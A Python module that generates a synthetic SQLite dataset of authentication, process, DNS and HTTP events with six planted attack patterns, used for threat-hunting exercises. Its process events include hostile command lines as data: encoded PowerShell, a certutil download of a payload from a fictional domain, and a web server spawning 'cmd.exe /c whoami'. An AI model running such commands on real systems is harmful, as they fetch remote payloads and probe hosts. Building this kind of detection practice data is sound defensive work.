"""Synthetic security telemetry generator.

Builds a SQLite database of authentication events, process executions, DNS
queries, and HTTP requests for a small fictional company over 14 days.
Most activity is benign office noise; six attack patterns are planted in it:

1. HTTP beaconing to a rare domain at near-fixed intervals (C2).
2. Password spraying from a single external IP against many users.
3. Lateral movement: one user authenticating to many hosts within an hour.
4. DNS tunneling: very long subdomain labels to one rare domain.
5. Off-hours interactive access to the production database server.
6. Office / web-server processes spawning shells (malicious macro, web shell).

The generator is fully deterministic for a given seed so hunts, tests, and
the demo always see the same dataset.
"""

from __future__ import annotations

import random
import sqlite3
import string
from datetime import datetime, timedelta
from pathlib import Path

SCHEMA = """
CREATE TABLE auth_events (
    id        INTEGER PRIMARY KEY,
    ts        TEXT NOT NULL,          -- 'YYYY-MM-DD HH:MM:SS'
    user_name TEXT NOT NULL,
    host      TEXT NOT NULL,          -- target host
    src_ip    TEXT NOT NULL,
    auth_type TEXT NOT NULL,          -- password | ssh_key | vpn | rdp
    success   INTEGER NOT NULL        -- 1 = success, 0 = failure
);
CREATE TABLE process_events (
    id             INTEGER PRIMARY KEY,
    ts             TEXT NOT NULL,
    host           TEXT NOT NULL,
    user_name      TEXT NOT NULL,
    process        TEXT NOT NULL,     -- child process image
    parent_process TEXT NOT NULL,
    cmdline        TEXT NOT NULL
);
CREATE TABLE dns_queries (
    id          INTEGER PRIMARY KEY,
    ts          TEXT NOT NULL,
    host        TEXT NOT NULL,        -- host that issued the query
    user_name   TEXT NOT NULL,
    query_name  TEXT NOT NULL,        -- full FQDN queried
    domain      TEXT NOT NULL,        -- registered (parent) domain
    query_type  TEXT NOT NULL         -- A | AAAA | TXT | MX
);
CREATE TABLE http_requests (
    id         INTEGER PRIMARY KEY,
    ts         TEXT NOT NULL,
    host       TEXT NOT NULL,
    user_name  TEXT NOT NULL,
    method     TEXT NOT NULL,
    domain     TEXT NOT NULL,
    url        TEXT NOT NULL,
    user_agent TEXT NOT NULL,
    status     INTEGER NOT NULL,
    bytes_out  INTEGER NOT NULL
);
CREATE INDEX idx_auth_user_ts ON auth_events(user_name, ts);
CREATE INDEX idx_auth_src_ts ON auth_events(src_ip, ts);
CREATE INDEX idx_http_host_domain_ts ON http_requests(host, domain, ts);
CREATE INDEX idx_dns_host_domain ON dns_queries(host, domain);
"""

START = datetime(2026, 1, 5, 8, 0, 0)  # a Monday
DAYS = 14

USERS = [
    "a.mensah", "b.kim", "c.dube", "d.osei", "e.novak", "f.haddad",
    "g.petrov", "h.nguyen", "i.wright", "j.okafor", "l.garcia", "m.brown",
]
DBA = "k.smith"            # database administrator
SERVICE_ACCOUNTS = ["svc_app", "svc_backup"]

WORKSTATIONS = ["WS-101", "WS-102", "WS-103", "WS-104", "WS-105", "WS-106"]
SERVERS = ["SRV-WEB-01", "SRV-FILE-01", "DB-PROD-01", "DC-01", "VPN-GW-01"]
LAPTOP = "LAP-201"
DB_HOST = "DB-PROD-01"

# Each interactive user has one or two "home" hosts they normally use.
HOME_HOSTS: dict[str, list[str]] = {
    "a.mensah": ["WS-101"],
    "b.kim": ["WS-102"],
    "c.dube": ["WS-103"],
    "d.osei": ["WS-105"],
    "e.novak": ["WS-104"],
    "f.haddad": [LAPTOP],
    "g.petrov": ["WS-106"],
    "h.nguyen": ["WS-101"],
    "i.wright": ["WS-103"],
    "j.okafor": ["WS-102"],
    "l.garcia": ["WS-105"],
    "m.brown": ["WS-106"],
    DBA: ["WS-104", "SRV-FILE-01"],
}
USER_IP: dict[str, str] = {
    user: f"10.0.1.{20 + i}" for i, user in enumerate(USERS + [DBA])
}
USER_IP["svc_app"] = "10.0.2.15"
USER_IP["svc_backup"] = "10.0.2.16"

BENIGN_DNS: list[tuple[str, str]] = [
    ("www.google.com", "google.com"),
    ("mail.google.com", "google.com"),
    ("github.com", "github.com"),
    ("api.github.com", "github.com"),
    ("raw.githubusercontent.com", "githubusercontent.com"),
    ("outlook.office365.com", "office365.com"),
    ("teams.microsoft.com", "microsoft.com"),
    ("login.microsoftonline.com", "microsoftonline.com"),
    ("update.microsoft.com", "microsoft.com"),
    ("pypi.org", "pypi.org"),
    ("files.pythonhosted.org", "pythonhosted.org"),
    ("app.slack.com", "slack.com"),
    ("intranet.corp.local", "corp.local"),
    ("files.corp.local", "corp.local"),
]
BENIGN_HTTP_DOMAINS = [
    "google.com", "github.com", "office365.com", "slack.com",
    "stackoverflow.com", "pypi.org", "news.ycombinator.com",
    "wikipedia.org", "amazon.com",
]
BROWSER_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/131.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 "
    "(KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0",
]
# (parent, child, example cmdline) pairs seen in normal workstation use.
BENIGN_WIN_PROCESSES: list[tuple[str, str, str]] = [
    ("explorer.exe", "chrome.exe", "chrome.exe https://intranet.corp.local"),
    ("explorer.exe", "outlook.exe", "outlook.exe"),
    ("explorer.exe", "winword.exe", "winword.exe report.docx"),
    ("explorer.exe", "excel.exe", "excel.exe budget.xlsx"),
    ("explorer.exe", "code.exe", "code.exe ."),
    ("code.exe", "node.exe", "node server.js"),
    ("code.exe", "python.exe", "python app.py"),
    ("explorer.exe", "teams.exe", "teams.exe"),
    ("svchost.exe", "spoolsv.exe", "spoolsv.exe"),
]
# Normal parent/child pairs on the Linux servers.
BENIGN_LINUX_PROCESSES: list[tuple[str, str, str]] = [
    ("systemd", "sshd", "sshd: accepted connection"),
    ("sshd", "bash", "-bash"),
    ("bash", "python3", "python3 /opt/app/worker.py"),
    ("bash", "ls", "ls -la /var/log"),
    ("systemd", "nginx", "nginx: master process"),
    ("systemd", "postgres", "postgres -D /var/lib/pgsql/data"),
    ("cron", "tar", "tar czf /backup/nightly.tgz /data"),
    ("bash", "vim", "vim /etc/hosts"),
]

# --- Planted-attack indicators (also used by tests and the demo) ----------
BEACON_HOST, BEACON_USER, BEACON_DOMAIN = "WS-104", "e.novak", "syncstat.net"
SPRAY_SRC_IP, SPRAY_HOST = "203.0.113.77", "VPN-GW-01"
LATERAL_USER = "j.okafor"
TUNNEL_HOST, TUNNEL_USER, TUNNEL_DOMAIN = LAPTOP, "f.haddad", "dnstx.net"
OFFHOURS_USER = "d.osei"
MACRO_HOST, MACRO_USER = "WS-103", "c.dube"


def _fmt(dt: datetime) -> str:
    """Format a datetime the way SQLite date functions expect."""
    return dt.strftime("%Y-%m-%d %H:%M:%S")


class TelemetryGenerator:
    """Generates the full synthetic dataset into in-memory row lists."""

    def __init__(self, seed: int = 20260105) -> None:
        self.rng = random.Random(seed)
        self.auth: list[tuple] = []
        self.procs: list[tuple] = []
        self.dns: list[tuple] = []
        self.http: list[tuple] = []

    # -- row helpers --------------------------------------------------------
    def _auth(self, dt: datetime, user: str, host: str, src: str,
              atype: str, ok: bool) -> None:
        self.auth.append((_fmt(dt), user, host, src, atype, 1 if ok else 0))

    def _proc(self, dt: datetime, host: str, user: str, parent: str,
              child: str, cmdline: str) -> None:
        self.procs.append((_fmt(dt), host, user, child, parent, cmdline))

    def _dns(self, dt: datetime, host: str, user: str, qname: str,
             domain: str, qtype: str = "A") -> None:
        self.dns.append((_fmt(dt), host, user, qname, domain, qtype))

    def _http(self, dt: datetime, host: str, user: str, method: str,
              domain: str, path: str, ua: str, status: int,
              bytes_out: int) -> None:
        self.http.append((_fmt(dt), host, user, method, domain,
                          f"https://{domain}{path}", ua, status, bytes_out))

    def _work_time(self, day: int) -> datetime:
        """A random timestamp inside business hours of the given day."""
        base = START + timedelta(days=day)
        return base + timedelta(hours=self.rng.randint(0, 9),
                                minutes=self.rng.randint(0, 59),
                                seconds=self.rng.randint(0, 59))

    # -- benign activity ----------------------------------------------------
    def _benign_day(self, day: int) -> None:
        rng = self.rng
        weekday = (START + timedelta(days=day)).weekday()
        for user in USERS:
            host = rng.choice(HOME_HOSTS[user])
            # Logons: a few per weekday, sparse on weekends.
            n_logons = rng.randint(2, 5) if weekday < 5 else rng.randint(0, 1)
            for _ in range(n_logons):
                self._auth(self._work_time(day), user, host, USER_IP[user],
                           rng.choice(["password", "ssh_key", "rdp"]),
                           rng.random() > 0.05)
            # Processes, DNS, and HTTP from the user's home host.
            for _ in range(rng.randint(3, 7)):
                parent, child, cmd = rng.choice(BENIGN_WIN_PROCESSES)
                self._proc(self._work_time(day), host, user, parent, child, cmd)
            for _ in range(rng.randint(4, 9)):
                qname, dom = rng.choice(BENIGN_DNS)
                self._dns(self._work_time(day), host, user, qname, dom,
                          rng.choice(["A", "A", "A", "AAAA"]))
            for _ in range(rng.randint(3, 8)):
                dom = rng.choice(BENIGN_HTTP_DOMAINS)
                self._http(self._work_time(day), host, user, "GET", dom,
                           rng.choice(["/", "/home", "/docs", "/search"]),
                           rng.choice(BROWSER_UAS), 200,
                           rng.randint(200, 60_000))
        # DBA looks after the database during business hours only.
        for _ in range(rng.randint(2, 4)):
            self._auth(self._work_time(day), DBA, DB_HOST, USER_IP[DBA],
                       "ssh_key", True)
        # Application service account queries the DB from the web server.
        for _ in range(rng.randint(4, 8)):
            self._auth(self._work_time(day), "svc_app", DB_HOST,
                       USER_IP["svc_app"], "password", True)
        # Ordinary server process noise.
        for host in ["SRV-WEB-01", "SRV-FILE-01", DB_HOST, "DC-01"]:
            for _ in range(rng.randint(2, 5)):
                parent, child, cmd = rng.choice(BENIGN_LINUX_PROCESSES)
                self._proc(self._work_time(day), host, "svc_app",
                           parent, child, cmd)

    # -- planted attacks ------------------------------------------------------
    def _attack_beaconing(self) -> None:
        """C2 beacon: WS-104 checks in with syncstat.net every ~5 minutes."""
        t = START + timedelta(days=2, hours=3, minutes=11)
        end = t + timedelta(days=2, hours=12)
        ua = "Mozilla/5.0 (compatible; MSIE 10.0; Windows NT 6.1; Trident/6.0)"
        while t < end:
            self._http(t, BEACON_HOST, BEACON_USER, "GET", BEACON_DOMAIN,
                       "/feed?id=8841", ua, 200, self.rng.randint(380, 460))
            self._dns(t, BEACON_HOST, BEACON_USER,
                      f"cdn.{BEACON_DOMAIN}", BEACON_DOMAIN)
            t += timedelta(seconds=300 + self.rng.randint(-12, 12))

    def _attack_password_spraying(self) -> None:
        """One external IP tries one password against many VPN accounts."""
        t = START + timedelta(days=4, hours=6, minutes=5)  # 14:05 on day 5
        targets = USERS + [DBA, "admin"]
        for user in targets:
            ok = user == "b.kim"  # the spray finds one valid password
            self._auth(t, user, SPRAY_HOST, SPRAY_SRC_IP, "vpn", ok)
            t += timedelta(seconds=self.rng.randint(40, 90))

    def _attack_lateral_movement(self) -> None:
        """j.okafor's credentials are used across 9 hosts in ~35 minutes."""
        t = START + timedelta(days=8, hours=-6, minutes=12)  # 02:12 on day 9
        hosts = ["WS-101", "WS-103", "WS-104", "WS-105", "WS-106",
                 "SRV-FILE-01", "SRV-WEB-01", "DC-01", DB_HOST]
        for host in hosts:
            self._auth(t, LATERAL_USER, host, USER_IP[LATERAL_USER],
                       "password", True)
            t += timedelta(minutes=self.rng.randint(2, 6))

    def _attack_dns_tunneling(self) -> None:
        """Long encoded subdomains carry data out through DNS TXT queries."""
        t = START + timedelta(days=10, hours=2, minutes=40)
        alphabet = string.ascii_lowercase + string.digits
        for _ in range(120):
            label = "".join(self.rng.choice(alphabet) for _ in range(48))
            self._dns(t, TUNNEL_HOST, TUNNEL_USER,
                      f"{label}.data.{TUNNEL_DOMAIN}", TUNNEL_DOMAIN, "TXT")
            t += timedelta(seconds=self.rng.randint(45, 90))

    def _attack_offhours_db(self) -> None:
        """A non-DBA user opens interactive sessions on DB-PROD-01 at night."""
        for day, hour in [(5, 2), (11, 3)]:
            t = START + timedelta(days=day, hours=hour - 8, minutes=31)
            for _ in range(2):
                self._auth(t, OFFHOURS_USER, DB_HOST, USER_IP[OFFHOURS_USER],
                           "password", True)
                t += timedelta(minutes=17)

    def _attack_suspicious_parents(self) -> None:
        """A Word macro drops PowerShell; the web server spawns a shell."""
        t1 = START + timedelta(days=7, hours=1, minutes=24)  # 09:24, day 8
        self._proc(t1, MACRO_HOST, MACRO_USER, "winword.exe", "powershell.exe",
                   "powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA")
        self._proc(t1 + timedelta(seconds=40), MACRO_HOST, MACRO_USER,
                   "powershell.exe", "certutil.exe",
                   "certutil.exe -urlcache -f http://syncstat.net/p.bin p.bin")
        t2 = START + timedelta(days=9, hours=5, minutes=3)  # day 10
        self._proc(t2, "SRV-WEB-01", "svc_app", "w3wp.exe", "cmd.exe",
                   "cmd.exe /c whoami")

    # -- assembly -------------------------------------------------------------
    def generate(self) -> dict[str, int]:
        """Generate all rows; returns per-table row counts."""
        for day in range(DAYS):
            self._benign_day(day)
        self._attack_beaconing()
        self._attack_password_spraying()
        self._attack_lateral_movement()
        self._attack_dns_tunneling()
        self._attack_offhours_db()
        self._attack_suspicious_parents()
        for rows in (self.auth, self.procs, self.dns, self.http):
            rows.sort(key=lambda r: r[0])
        return {"auth_events": len(self.auth),
                "process_events": len(self.procs),
                "dns_queries": len(self.dns),
                "http_requests": len(self.http)}

    def write_db(self, db_path: str | Path) -> dict[str, int]:
        """Generate the dataset and write it to a SQLite file."""
        counts = self.generate()
        path = Path(db_path)
        path.parent.mkdir(parents=True, exist_ok=True)
        if path.exists():
            path.unlink()
        conn = sqlite3.connect(path)
        try:
            conn.executescript(SCHEMA)
            conn.executemany(
                "INSERT INTO auth_events"
                " (ts, user_name, host, src_ip, auth_type, success)"
                " VALUES (?, ?, ?, ?, ?, ?)", self.auth)
            conn.executemany(
                "INSERT INTO process_events"
                " (ts, host, user_name, process, parent_process, cmdline)"
                " VALUES (?, ?, ?, ?, ?, ?)", self.procs)
            conn.executemany(
                "INSERT INTO dns_queries"
                " (ts, host, user_name, query_name, domain, query_type)"
                " VALUES (?, ?, ?, ?, ?, ?)", self.dns)
            conn.executemany(
                "INSERT INTO http_requests"
                " (ts, host, user_name, method, domain, url, user_agent,"
                "  status, bytes_out)"
                " VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)", self.http)
            conn.commit()
        finally:
            conn.close()
        return counts
